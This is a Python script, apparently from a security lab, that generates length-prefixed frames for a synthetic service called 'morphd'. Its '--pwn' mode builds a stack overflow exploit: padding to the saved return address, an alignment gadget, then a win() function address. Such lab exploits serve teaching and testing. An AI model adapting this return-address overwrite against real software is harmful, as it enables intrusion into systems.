#!/usr/bin/env python3
"""Generate a morphd frame. Synthetic lab trigger, not a weapon.

Usage:
  python3 trigger.py --len 480 --fill A > trigger.bin
  python3 trigger.py --pwn 278 --win 0x4011b6 --ret 0x40101a > exploit.bin
"""

from __future__ import annotations

import argparse
import struct
import sys


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="Generate a synthetic morphd binary frame.")
    ap.add_argument("--len", type=int, default=480, help="declared length (payload bytes)")
    ap.add_argument("--fill", default="A", help="fill byte/pattern repeated and sliced to --len")
    ap.add_argument("--pwn", type=int, default=0, help="offset to saved RIP (nopt build)")
    ap.add_argument("--win", type=lambda x: int(x, 0), default=0, help="win() address (required with --pwn)")
    ap.add_argument("--ret", type=lambda x: int(x, 0), default=0, help="ret gadget (alignment)")
    args = ap.parse_args(argv)

    if args.pwn < 0:
        raise SystemExit("--pwn offset must be non-negative")

    if args.pwn:
        if not args.win:
            raise SystemExit("--pwn requires --win <addr>")
        payload = b"A" * args.pwn
        if args.ret:
            payload += struct.pack("<Q", args.ret)
        payload += struct.pack("<Q", args.win)
        body = payload
    else:
        if args.len < 0:
            raise SystemExit("--len must be non-negative")
        fill = args.fill.encode("utf-8")
        if not fill:
            raise SystemExit("--fill must not be empty")
        if args.len == 0:
            body = b""
        else:
            repeats = (args.len + len(fill) - 1) // len(fill)
            body = (fill * repeats)[: args.len]

    if len(body) > 0xFFFF:
        raise SystemExit("payload too large for a 16-bit length field")

    sys.stdout.buffer.write(struct.pack(">H", len(body)) + body)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
